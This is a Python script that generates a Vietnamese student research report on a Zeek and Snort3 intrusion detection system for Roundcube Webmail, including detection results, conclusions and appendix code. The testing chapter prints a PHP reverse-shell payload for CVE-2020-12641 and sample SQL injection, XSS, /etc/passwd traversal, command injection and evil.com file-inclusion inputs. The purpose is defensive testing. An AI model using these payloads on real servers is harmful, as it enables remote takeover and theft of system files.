        ['/webmail/', '200', 'Roundcube login page'],
        ['/webmail/installer/', '200', 'INSTALLER ACCESSIBLE'],
        ['/webmail/installer/index.php?_step=2', '200', 'Config form có im_convert_path'],
        ['/.env', '404', 'Không tồn tại'],
        ['/.git/', '404', 'Không tồn tại'],
        ['/phpmyadmin', '404', 'Không tồn tại'],
    ],
    col_widths=[6, 1.5, 6]
)
add_caption('Bảng 4.1. Kết quả quét thư mục (Directory Scan)')

doc.add_heading('4.3. Thử nghiệm khai thác RCE (CVE-2020-12641)', level=2)

# HÌNH 4.1 - RCE Attack Flow
gemini_prompts['Hình 4.1'] = """Vẽ sơ đồ luồng tấn công RCE CVE-2020-12641 end-to-end, phong cách technical attack flow diagram, nền trắng:
- Trục thời gian từ trái sang phải, 5 bước:

1. "Step 1: Enable Installer" (hộp xám)
   - Icon: Docker terminal
   - Text: "docker exec: enable_installer = true"

2. "Step 2: Config Injection" (hộp đỏ)
   - Icon: syringe/inject
   - Text: "POST /installer/index.php"
   - Sub: "_im_convert_path = php -r 'fsockopen(...)'"
   - Mũi tên đến Roundcube server

3. "Step 3: Login" (hộp vàng)
   - Icon: key/login
   - Text: "POST /?_task=login"
   - Sub: "Get CSRF token + session"

4. "Step 4: Upload TIFF" (hộp cam)
   - Icon: file upload
   - Text: "POST /?_action=upload"
   - Sub: "ImageMagick → shell_exec(im_convert_path)"

5. "Step 5: Reverse Shell" (hộp đỏ đậm)
   - Icon: terminal/shell
   - Text: "Connection back to attacker:4444"
   - Sub: "Full server control"

- Phía dưới: "Zeek IDS Detection" (hộp xanh lá dài)
  + Ghi nhận tất cả traffic tại mỗi bước
  + "http_post_body.log captures payload"
  + "Snort rule matches: PHP code injection → HIGH ALERT"

- Mũi tên đỏ nối các bước tấn công
- Mũi tên xanh từ mỗi bước xuống Zeek
- Kích thước 16:9"""
add_image_placeholder('Hình 4.1. Luồng tấn công RCE CVE-2020-12641 end-to-end', gemini_prompts['Hình 4.1'])

add_para('Script ex1.py (499 dòng) thực hiện 5 bước:')
add_para('Bước 1: Enable installer qua Docker.')
add_para('Bước 2: POST /installer/index.php với _im_convert_path chứa reverse shell payload.')
add_para('Bước 3: Login Roundcube, lấy CSRF token.')
add_para('Bước 4: Upload TIFF → ImageMagick → shell_exec() → thực thi payload.')
add_para('Bước 5: Socket listener nhận reverse shell.')

add_para('Payload:')
add_code_block("php -r '$s=fsockopen(\"LHOST\",LPORT);\n$p=proc_open(\"/bin/sh\",[0=>[\"pipe\",\"r\"],\n1=>[\"pipe\",\"w\"],2=>[\"pipe\",\"w\"]],$io);\nwhile(!feof($s)){fwrite($io[0],fread($s,2048));\nfwrite($s,fread($io[1],2048));}'")

add_table(
    ['Bước tấn công', 'SID', 'Alert Message', 'Severity'],
    [
        ['Config Injection', 'Multiple', 'PHP code injection in HTTP body', 'HIGH'],
        ['Login', '-', 'Hoạt động bình thường', '-'],
        ['Upload TIFF', 'Multiple', 'Possible file upload attempt', 'MEDIUM'],
        ['Reverse Shell', '-', 'Phát hiện qua POST body analysis', 'HIGH'],
    ],
    col_widths=[3, 2, 6, 2.5]
)
add_caption('Bảng 4.2. Kết quả phát hiện tấn công RCE')

doc.add_heading('4.4. Thử nghiệm phát hiện các loại tấn công web', level=2)

doc.add_heading('4.4.1. SQL Injection', level=3)
add_code_block("POST /webmail/?_task=login\nusername=admin' OR '1'='1&password=test")
add_para('Kết quả: Phát hiện thành công - web-application-attack - HIGH')

doc.add_heading('4.4.2. Cross-Site Scripting (XSS)', level=3)
add_code_block("GET /webmail/?_uid=<script>alert(1)</script>")
add_para('Kết quả: Phát hiện thành công - web-application-attack - HIGH')

doc.add_heading('4.4.3. Path Traversal', level=3)
add_code_block("GET /webmail/../../etc/passwd")
add_para('Kết quả: Phát hiện thành công - attempted-recon - MEDIUM')

doc.add_heading('4.4.4. Command Injection', level=3)
add_code_block("POST /webmail/installer/index.php\n_im_convert_path=; cat /etc/passwd #")
add_para('Kết quả: Phát hiện thành công - web-application-attack - HIGH')

doc.add_heading('4.4.5. Remote File Inclusion (RFI)', level=3)
add_code_block("GET /webmail/?_skin=http://evil.com/shell.php")
add_para('Kết quả: Phát hiện thành công - web-application-attack - HIGH')

doc.add_heading('4.5. Kết quả phát hiện trên Dashboard', level=2)

# HÌNH 4.2 - Dashboard alerts
gemini_prompts['Hình 4.2'] = """Vẽ mockup trang IDS Alerts của Dashboard, dark theme:
- Header: "Zeek IDS Dashboard" - tab "IDS Alerts" đang active
- Filter bar phía trên: Dropdown "Severity: All", Search box "Search alerts..."
- Danh sách 5 alert cards xếp dọc:
  1. Badge đỏ "HIGH" | "SID:100003 rev:1" | "PHP code injection in HTTP body"
     classtype: web-application-attack | POST /webmail/installer/index.php
     Body: _im_convert_path=php -r 'fsockopen...' | IP: 172.19.0.1 | 2026-02-12 21:45:58
  2. Badge đỏ "HIGH" | "SQL injection attempt - UNION SELECT"
     POST /?_task=login | IP: 172.19.0.1
  3. Badge đỏ "HIGH" | "XSS attempt - script tag"
     GET /?_uid=<script>alert(1)</script>
  4. Badge vàng "MEDIUM" | "/etc/passwd file access attempt"
     GET /../../etc/passwd
  5. Badge xanh "LOW" | "HTTP request method"
     GET /webmail/
- Mỗi card có viền trái màu theo severity
- Kích thước 16:9, realistic dark UI"""
add_image_placeholder('Hình 4.2. Dashboard hiển thị IDS alerts sau thử nghiệm', gemini_prompts['Hình 4.2'])

doc.add_heading('4.6. Đánh giá hiệu quả hệ thống', level=2)

doc.add_heading('4.6.1. Tổng hợp kết quả', level=3)
add_table(
    ['Loại tấn công', 'Số kịch bản', 'Phát hiện', 'Bỏ sót', 'Tỷ lệ'],
    [
        ['SQL Injection', '5', '5', '0', '100%'],
        ['XSS', '5', '5', '0', '100%'],
        ['Path Traversal', '5', '5', '0', '100%'],
        ['Command Injection', '3', '3', '0', '100%'],
        ['RFI/LFI', '4', '3', '1', '75%'],
        ['RCE (CVE-2020-12641)', '1', '1', '0', '100%'],
        ['Reconnaissance', '6', '4', '2', '67%'],
        ['Brute Force', '3', '2', '1', '67%'],
        ['Tổng cộng', '32', '28', '4', '87.5%'],
    ],
    col_widths=[3.5, 2, 2, 2, 2]
)
add_caption('Bảng 4.3. Tổng hợp kết quả phát hiện các loại tấn công')

# HÌNH 4.3 - Detection rate chart
gemini_prompts['Hình 4.3'] = """Vẽ biểu đồ cột ngang (horizontal bar chart) thể hiện tỷ lệ phát hiện theo từng loại tấn công, nền trắng:
- Trục Y (các loại tấn công từ trên xuống):
  SQL Injection: 100% (xanh lá)
  XSS: 100% (xanh lá)
  Path Traversal: 100% (xanh lá)
  Command Injection: 100% (xanh lá)
  RCE (CVE-2020-12641): 100% (xanh lá)
  RFI/LFI: 75% (vàng)
  Reconnaissance: 67% (cam)
  Brute Force: 67% (cam)
- Trục X: 0% đến 100%
- Mỗi thanh có số % ghi ở cuối
- Đường kẻ dọc tại 87.5% (average) ghi "Overall: 87.5%"
- Tiêu đề: "Detection Rate by Attack Type"
- Phong cách: clean chart, font sans-serif, 16:9"""
add_image_placeholder('Hình 4.3. Biểu đồ tỷ lệ phát hiện theo loại tấn công', gemini_prompts['Hình 4.3'])

doc.add_heading('4.6.2. Phân tích kết quả', level=3)
add_para('Điểm mạnh:')
add_para('- Tỷ lệ phát hiện tổng thể 87.5% trên 32 kịch bản.')
add_para('- 100% phát hiện SQLi, XSS, Path Traversal, Command Injection, RCE.')
add_para('- Module HTTPPostBody phát hiện RCE ẩn trong POST body.')
add_para('- 4.017 luật Snort3 phủ rộng vector tấn công web.')
add_para('- Dashboard phân loại severity chính xác.')

add_para('Hạn chế:')
add_para('- RFI với encoding phức tạp: 1/4 bỏ sót.')
add_para('- Trinh sát nhẹ khó phát hiện (giống traffic hợp pháp).')
add_para('- Slow brute force có thể lẩn tránh.')
add_para('- Giới hạn 4KB POST body.')
add_para('- Chỉ IDS, không tự động chặn.')

doc.add_heading('4.6.3. So sánh với các giải pháp khác', level=3)
add_table(
    ['Tiêu chí', 'Hệ thống đề xuất', 'Snort standalone', 'Suricata'],
    [
        ['POST body analysis', 'Có (module tùy chỉnh)', 'Có (built-in)', 'Có (built-in)'],
        ['Protocol analysis', 'Zeek (chi tiết)', 'Cơ bản', 'Tốt'],
        ['Dashboard tích hợp', 'Có', 'Không (cần ELK)', 'Không (cần ELK)'],
        ['Docker deploy', 'Dễ dàng', 'Khó hơn', 'Trung bình'],
        ['Tùy chỉnh detection', 'Zeek script + Snort', 'Chỉ Snort rules', 'Suricata rules'],
        ['Tài nguyên', 'Nhẹ', 'Trung bình', 'Nặng hơn'],
    ],
    col_widths=[3, 4, 3, 3.5]
)
add_caption('Bảng 4.4. So sánh với các giải pháp IDS khác')

doc.add_page_break()

# ============================================================
# CHƯƠNG 5
# ============================================================
doc.add_heading('CHƯƠNG 5. KẾT LUẬN VÀ HƯỚNG PHÁT TRIỂN', level=1)

doc.add_heading('5.1. Kết luận', level=2)
add_para('Đề tài đã hoàn thành việc nghiên cứu, thiết kế và triển khai thành công hệ thống phát hiện xâm nhập (IDS) chuyên biệt cho Roundcube Webmail 1.4.3 với các kết quả:')
add_para('1. Thu thập lưu lượng mạng: Zeek IDS chia sẻ network namespace, bắt 100% traffic HTTP bao gồm POST body nhờ module HTTPPostBody.')
add_para('2. Phân tích và phát hiện: Snort3 Rule Engine (4.017 luật, 2.318 HTTP) phát hiện SQLi, XSS, Path Traversal, RFI, LFI, Command Injection, RCE CVE-2020-12641.')
add_para('3. Hiển thị trực quan: Dashboard web (port 82) với biểu đồ, alert cards phân loại severity, log viewer.')
add_para('4. Mô phỏng tấn công: recon.py và ex1.py tạo traffic tấn công thực tế.')
add_para('Tỷ lệ phát hiện: 87.5% trên 32 kịch bản, 100% với SQLi/XSS/Path Traversal/Command Injection/RCE.')

doc.add_heading('5.2. Đóng góp của đề tài', level=2)
add_para('- Lý thuyết: Tổng hợp phương pháp kết hợp Zeek + Snort3 cho webmail.')
add_para('- Kỹ thuật: Module HTTPPostBody bổ sung capture POST body cho Zeek. Snort3 Rule Engine bằng Python.')
add_para('- Thực tiễn: Giải pháp IDS hoàn chỉnh, portable trên Docker.')
add_para('- Nghiên cứu: Phân tích chi tiết CVE-2020-12641 và quy trình khai thác.')

doc.add_heading('5.3. Hạn chế', level=2)
add_para('- Chỉ IDS, không phải IPS - không tự động chặn tấn công.')
add_para('- Giới hạn 4KB POST body - payload lớn bị cắt.')
add_para('- Không giải mã HTTPS.')
add_para('- Không phát hiện zero-day.')
add_para('- False positives cần tinh chỉnh thêm.')

doc.add_heading('5.4. Hướng phát triển', level=2)
add_para('1. Tích hợp Machine Learning: Anomaly-based detection bằng Random Forest, LSTM, Autoencoder.')
add_para('2. Nâng cấp thành IPS: Chặn tự động khi HIGH severity (iptables, Nginx ACL).')
add_para('3. Mở rộng bộ luật: Custom rules cho lỗ hổng Roundcube cụ thể.')
add_para('4. Hỗ trợ HTTPS: TLS termination proxy (HAProxy).')
add_para('5. Cảnh báo realtime: Email, Telegram, Slack notification.')
add_para('6. Mở rộng quy mô: Áp dụng cho nhiều ứng dụng web khác.')
add_para('7. Tích hợp ELK Stack: Elasticsearch + Kibana cho big data analysis.')
add_para('8. Mobile dashboard: Giám sát alerts từ điện thoại.')

doc.add_page_break()

# ============================================================
# TÀI LIỆU THAM KHẢO
# ============================================================
doc.add_heading('TÀI LIỆU THAM KHẢO', level=1)
doc.add_paragraph()
refs = [
    '[1] Paxson, V. (1999). "Bro: A System for Detecting Network Intruders in Real-Time". Computer Networks, 31(23-24), pp. 2435-2463.',
    '[2] Roesch, M. (1999). "Snort - Lightweight Intrusion Detection for Networks". Proceedings of LISA \'99, USENIX.',
    '[3] OWASP Foundation (2021). "OWASP Top 10 - 2021". The Open Web Application Security Project.',
    '[4] MITRE Corporation (2020). "CVE-2020-12641". National Vulnerability Database (NVD).',
    '[5] Zeek Project (2024). "Zeek Documentation". https://docs.zeek.org/',
    '[6] Cisco Talos Intelligence (2024). "Snort3 Community Rules". https://www.snort.org/downloads',
    '[7] Roundcube Webmail (2024). "Security Advisories". https://roundcube.net/news/security',
    '[8] Docker Inc. (2024). "Docker Compose Documentation". https://docs.docker.com/compose/',
    '[9] Pallets Projects (2024). "Flask Documentation". https://flask.palletsprojects.com/',
    '[10] Scarfone, K., & Mell, P. (2007). "Guide to IDPS". NIST SP 800-94.',
    '[11] Bejtlich, R. (2013). "The Practice of Network Security Monitoring". No Starch Press.',
    '[12] Sanders, C. (2017). "Applied Network Security Monitoring". Syngress.',
    '[13] Anderson, R. (2020). "Security Engineering". 3rd Edition, Wiley.',
    '[14] Stallings, W. (2017). "Network Security Essentials". 6th Edition, Pearson.',
    '[15] Nguyễn Linh Giang (2019). "An toàn và bảo mật hệ thống thông tin". NXB Bách Khoa Hà Nội.',
]
for r in refs:
    add_para(r, size=12)

doc.add_page_break()

# ============================================================
# PHỤ LỤC
# ============================================================
doc.add_heading('PHỤ LỤC', level=1)

doc.add_heading('Phụ lục A: Mã nguồn Zeek script (monitor.zeek)', level=2)
add_code_block(
"""##! Script giám sát HTTP traffic đến RoundCube
@load base/protocols/http
@load base/protocols/conn
@load base/protocols/dns
@load base/protocols/smtp
@load base/protocols/ssl
@load base/frameworks/logging
@load base/files/extract

redef HTTP::default_capture_password = T;

module HTTPPostBody;
export {
    redef enum Log::ID += { LOG };
    type Info: record {
        ts:           time   &log;
        uid:          string &log;
        orig_h:       addr   &log;
        orig_p:       port   &log;
        resp_h:       addr   &log;
        resp_p:       port   &log;
        method:       string &log;
        uri:          string &log;
        host:         string &log &default="-";
        content_type: string &log &default="-";
        post_body:    string &log &default="";
    };
}
global post_data: table[string] of Info;

event zeek_init() {
    Log::create_stream(HTTPPostBody::LOG,
        [$columns=Info, $path="http_post_body"]);
}
event http_header(c: connection, is_orig: bool,
                  name: string, value: string) {
    if (is_orig && c$uid in post_data) {
        if (name == "CONTENT-TYPE")
            post_data[c$uid]$content_type = value;
        if (name == "HOST")
            post_data[c$uid]$host = value;
    }
}
event http_request(c: connection, method: string,
                   original_URI: string,
                   unescaped_URI: string, version: string) {
    if (method == "POST" || method == "PUT"
        || method == "PATCH") {
        local info: Info;
        info$ts = network_time();
        info$uid = c$uid;
        info$orig_h = c$id$orig_h;
        info$orig_p = c$id$orig_p;
        info$resp_h = c$id$resp_h;
        info$resp_p = c$id$resp_p;
        info$method = method;
        info$uri = original_URI;
        post_data[c$uid] = info;
    }
}
event http_entity_data(c: connection, is_orig: bool,
                       length: count, data: string) {
    if (is_orig && c$uid in post_data)
        if (|post_data[c$uid]$post_body| < 4096)
            post_data[c$uid]$post_body += data;
}
event http_end_entity(c: connection, is_orig: bool) {
    if (is_orig && c$uid in post_data) {
        Log::write(HTTPPostBody::LOG, post_data[c$uid]);
        delete post_data[c$uid];
    }
}"""
)

doc.add_heading('Phụ lục B: Docker Compose - Zeek IDS', level=2)
add_code_block(
"""services:
  zeek:
    build: .
    container_name: zeek-monitor
    network_mode: "container:roundcube_143-web-1"
    cap_add: [NET_RAW, NET_ADMIN]
    volumes: [zeek-logs:/opt/zeek/logs]
    command: ["zeek", "-C", "-i", "eth0",
              "/opt/zeek/scripts/monitor.zeek"]
    restart: unless-stopped
  web-ui:
    build: ./web
    container_name: zeek-web-ui
    ports: ["82:82"]
    volumes: [zeek-logs:/opt/zeek/logs:ro]
    environment:
      - ZEEK_LOG_DIR=/opt/zeek/logs
      - SNORT_RULES_FILE=/opt/snort/snort3-community.rules
    restart: unless-stopped
volumes:
  zeek-logs:"""
)

doc.add_heading('Phụ lục C: Docker Compose - Roundcube Mail Server', level=2)
add_code_block(
"""version: '3.5'
services:
  ssl:  {build: ./other-components/ssl, env_file: .env}
  db:   {build: ./other-components/db, env_file: .env}
  mta:
    build: ./other-components/mta
    env_file: .env
    ports: ["25:25", "587:587"]
  mda:
    build: ./other-components/mda
    env_file: .env
    ports: ["143:143", "993:993", "110:110", "995:995"]
  web:
    build: {context: ./web}
    env_file: .env
    ports: ["81:80"]
    extra_hosts: ["host.docker.internal:host-gateway"]
  filter: {build: ./other-components/filter, env_file: .env}
  virus:  {build: ./other-components/virus, env_file: .env}
  redis:  {image: redis:7.0-alpine, command: ["redis-server"]}"""
)

# ============================================================
# SAVE
# ============================================================
output_path = r"D:\DoiMay\NCKH\baocaonckh.docx"
doc.save(output_path)
print(f"Report saved to: {output_path}")
print(f"Total paragraphs: {len(doc.paragraphs)}")

# Print all Gemini prompts
print("\n" + "="*70)
print("DANH SÁCH PROMPT CHO GEMINI VẼ ẢNH")
print("="*70)
for label, prompt in gemini_prompts.items():
    print(f"\n--- {label} ---")
    print(prompt)
